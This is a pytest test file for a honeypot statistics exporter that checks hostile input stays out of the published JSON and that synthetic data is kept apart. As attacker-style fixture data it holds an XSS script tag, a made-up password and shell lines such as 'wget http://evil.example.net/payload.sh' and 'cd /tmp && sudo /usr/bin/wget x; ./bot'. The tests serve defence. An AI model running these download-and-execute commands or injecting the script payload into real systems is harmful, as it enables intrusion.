import json

import pytest

from honeytrail import exporter, geo, sample

XSS = "<script>alert(1)</script>"
SECRET = "hunter2-Passw0rd"  # gitleaks:allow - made up, must never be published
URL = "http://evil.example.net/payload.sh"
IP = "203.0.113.77"


def event(eventid, **fields):
    return {
        "eventid": eventid,
        "src_ip": IP,
        "session": "s1",
        "timestamp": "2026-02-01T10:00:00.000000Z",
        **fields,
    }


def alert(rule_id="100140", location="/honeytrail/pulled/feed.json", **data):
    data = {"session": "s1", "timestamp": "t1", "eventid": "cowrie.command.input", **data}
    return {"rule": {"id": rule_id}, "location": location, "data": data}


def build(events, alerts=(), synthetic=False, lookup=lambda ip: "NL"):
    return exporter.build(events, alerts, lookup, synthetic=synthetic)


CONNECT = event("cowrie.session.connect")


def test_hostile_content_never_reaches_the_output():
    events = [
        CONNECT,
        event("cowrie.login.failed", username=XSS, password=SECRET),
        event("cowrie.login.failed", username=SECRET, password=SECRET),
        event("cowrie.login.failed", username=IP, password=XSS),
        event("cowrie.command.input", input=f"wget {URL}; echo {XSS} {SECRET}"),
        event("cowrie.command.input", input=f"{XSS}"),
        event("cowrie.command.input", input=f"{SECRET} --run"),
        event("cowrie.client.version", version=XSS),
        event("cowrie.session.file_download", url=URL, shasum="ab" * 32),
        event(XSS),
    ]
    stats = build(events, [alert(input=XSS)])
    text = json.dumps(stats)
    for bad in ("<", ">", "script", SECRET, "evil", "http", IP, "203.0", "ab" * 32):
        assert bad not in text, bad
    assert stats["usernames"] == {"top": [], "other": 3}
    assert {"name": "wget", "count": 1} in stats["commands"]["top"]


@pytest.mark.parametrize(
    "value",
    [XSS, IP, URL, "a@b.c", "x" * 61, "caf\u00e9", "", "line\nbreak", 1.5, None, b"x"],
)
def test_last_gate_refuses_unexpected_values(value, tmp_path):
    with pytest.raises(ValueError, match="refusing to publish"):
        exporter.write({"totals": [value]}, tmp_path / "stats.json")
    assert not (tmp_path / "stats.json").exists()


@pytest.mark.parametrize(
    "broken",
    [
        {"timestamp": "yesterday"},
        {"timestamp": None},
        {"src_ip": "not-an-ip"},
        {"src_ip": ["203.0.113.1"]},
        {"eventid": {"a": 1}},
    ],
)
def test_malformed_events_are_skipped(broken):
    assert build([CONNECT, {**CONNECT, **broken}])["totals"]["sessions"] == 1


def test_counts():
    events = [
        CONNECT,
        event("cowrie.session.connect", timestamp="2026-02-03T00:00:00Z", src_ip="203.0.113.1"),
        event("cowrie.login.failed", username="root"),
        event("cowrie.login.success", username="root"),
        event("cowrie.command.input", input="cd /tmp && sudo /usr/bin/wget x; ./bot"),
    ]
    stats = build(events)
    assert stats["totals"] == {
        "sessions": 2,
        "sources": 2,
        "failed_logins": 1,
        "successful_logins": 1,
        "command_lines": 1,
        "detections": 0,
    }
    assert [d["sessions"] for d in stats["daily"]] == [1, 0, 1]
    assert stats["usernames"]["top"] == [{"name": "root", "count": 2}]
    assert stats["commands"] == {
        "top": [{"name": "cd", "count": 1}, {"name": "wget", "count": 1}],
        "other": 1,
    }
    assert stats["countries"]["top"] == [{"name": "NL", "count": 2}]


def test_synthetic_and_real_data_never_mix():
    fake = {**CONNECT, "synthetic": True}
    assert build([CONNECT, fake])["totals"]["sessions"] == 1
    assert build([CONNECT, fake], synthetic=True)["synthetic"] is True
    with pytest.raises(ValueError, match="no sessions"):
        build([fake])
    alerts = [
        alert(),
        alert(location="/honeytrail/sample/cowrie.json", synthetic="true"),
        alert(location="/honeytrail/local/cowrie.json"),
        alert(synthetic="true"),
    ]
    assert build([CONNECT], alerts)["totals"]["detections"] == 1


def test_alerts_are_counted_once_and_mapped_to_techniques():
    alerts = [
        alert(),
        alert(),  # the same log line read twice
        alert(timestamp="t2"),
        alert("100120"),
        alert("5715"),  # not one of ours
        {"rule": None, "data": None},
        {},
    ]
    stats = build([CONNECT], alerts)
    counts = {t["id"]: t["count"] for t in stats["techniques"]}
    assert stats["totals"]["detections"] == 3
    assert counts["T1105"] == 2
    assert counts["T1110.001"] == counts["T1078"] == 1


def test_long_histories_are_capped():
    old = event("cowrie.session.connect", timestamp="1999-01-01T00:00:00Z")
    assert len(build([old, CONNECT])["daily"]) == exporter.MAX_DAYS


def test_made_up_countries_cover_every_sample_address():
    lookup = geo.synthetic_lookup()
    assert all(lookup(e["src_ip"]) != geo.UNKNOWN for e in sample.generate())
    assert lookup("8.8.8.8") == geo.UNKNOWN
